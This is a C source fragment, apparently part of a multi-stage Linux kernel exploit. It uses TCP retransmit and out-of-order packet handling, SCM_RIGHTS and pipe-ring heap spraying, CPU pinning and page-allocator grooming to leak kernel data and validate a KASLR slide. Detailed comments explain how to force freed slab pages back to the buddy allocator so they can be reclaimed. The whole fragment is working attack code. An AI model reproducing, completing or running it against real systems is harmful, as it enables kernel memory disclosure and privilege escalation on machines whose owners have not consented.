			if (stage->pipes[pi][1] >= 0)
				(void)close(stage->pipes[pi][1]);
			stage->pipes[pi][0] = -1;
			stage->pipes[pi][1] = -1;
		}
		free(stage->pipes);
		stage->pipes = NULL;
		stage->pipes_made = 0;
		distinct_quarantine("default pipe precreation failed", false);
	}
	fprintf(stderr, "LEAKMARK pipes_created\n");
	{
		unsigned int shrunk = full_shrink_leak_pipes(stage->pipes,
							     stage->pipes_made);

		fprintf(stderr, "LEAKMARK pipes_shrunk=%u\n", shrunk);
	}

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;
	fprintf(stderr, "LEAKMARK aux_joined\n");
	usleep(50000);

	error_number = read_ooo_packets(stage->aux.rx, &aux_ooo);
	if (error_number != 0)
		aux_ooo = 0;
	fprintf(stderr, "LEAKAUX final_ooo=%u\n", aux_ooo);
	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	error_number = wait_for_queued_bytes(
		stage->aux.rx, (int)(FULL_LEAK_LOST_SIZE + FULL_LEAK_AUX_B_SIZE),
		deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
	if (error_number != 0)
		distinct_quarantine("leak retransmit failed", false);
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	/* Pack kmalloc-cg-4k (SCM_RIGHTS scm_fp_list) immediately before the
	 * target order-3 page is released: doing this before the ~200 ms
	 * L-retransmit wait lets background frees repopulate partial slabs,
	 * so the pipe rings reuse old objects instead of requesting the
	 * just-freed page. */
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	pin_check_effective(q_cpu, "leak_drain");
	(void)full_scm_drain_prepare();
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);
	error_number = consume_exact(stage->aux.rx, FULL_LEAK_LOST_SIZE);
	if (error_number != 0)
		distinct_quarantine("leak L consume failed", false);
	fprintf(stderr, "LEAKMARK ack\n");
	if (getenv("CLOSE_AUXTX") && stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		fprintf(stderr, "LEAKMARK aux_tx_closed\n");
	}
	if (getenv("SPRAY_PAGES")) {
		unsigned long n = strtoul(getenv("SPRAY_PAGES"), NULL, 0);
		static void *spray_hold;
		size_t len = n * 4096UL;
		unsigned char *p = mmap_compat(len, PROT_READ | PROT_WRITE,
					MAP_PRIVATE | MAP_ANONYMOUS);
		if (p != MAP_FAILED) {
			for (size_t k = 0; k < len; k += 4096UL) p[k] = 0x5a;
			spray_hold = p;
			fprintf(stderr, "LEAKMARK sprayed_pages=%lu\n", n);
		}
	}

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	pin_check_effective(q_cpu, "resize");
	stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
						      stage->pipes_made);
	if (stage->pipes_resized < FULL_LEAK_MIN_RESIZED_PIPES) {
		fprintf(stderr,
			"LEAK_PIPES insufficient resized=%u min=%u\n",
			stage->pipes_resized, FULL_LEAK_MIN_RESIZED_PIPES);
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_resized);
	if (stage->pipes_filled != stage->pipes_resized) {
		fprintf(stderr,
			"LEAK_PIPES fill_failed filled=%u resized=%u\n",
			stage->pipes_filled, stage->pipes_resized);
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	fprintf(stderr, "LEAKMARK pipes_filled\n");

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	fprintf(stderr, "LEAKMARK scan_done\n");
	if (error_number != 0) {
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	if (!distinct_validate_slide(candidate, validated_slide)) {
		full_leak_fail_cleanup(stage, old_cpu, morph_cpu, v_cpu, q_cpu);
		return false;
	}
	{
		unsigned int made = stage->pipes_made;
		unsigned int closed;
		int cleanup_cpu = -1;

		/* Free the cg-4k pipe rings away from the Stage B/C reclaim
		 * CPUs: closing ~250 order-3 pipe slabs on q_cpu drains PCP
		 * high-order state right before the Stage B stale-slab reclaim
		 * and makes the target order-2 page get discarded to buddy and
		 * coalesced. */
		cleanup_cpu = full_leak_cleanup_cpu(old_cpu, morph_cpu,
						    v_cpu, q_cpu);
		if (cleanup_cpu >= 0)
			(void)pin_current_thread(cleanup_cpu);
		closed = full_close_leak_pipes(stage);
		if (closed != 2U * made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
		/* Also free the Stage A decoy fclone objects away from q_cpu:
		 * 8192 pairs release ~750 order-2 fclone slabs, and doing that
		 * on q_cpu right before Stage B floods its PCP order-2 list
		 * and forces the stale slab page out to buddy. */
		decoy_dispose_after_purge(&stage->decoys);
		if (cleanup_cpu >= 0)
			(void)pin_current_thread(q_cpu);
	}
	/* Keep the SCM_RIGHTS drain pool alive through Stage B/C: closing
	 * its 12288 messages frees ~1500 order-3 cg-4k slabs plus AF_UNIX
	 * skbs on q_cpu and destabilizes the PCP lists Stage B relies on.
	 * release_safe_pools() frees it at exit/pause. */
	stage->candidate_valid = true;
	return true;
}
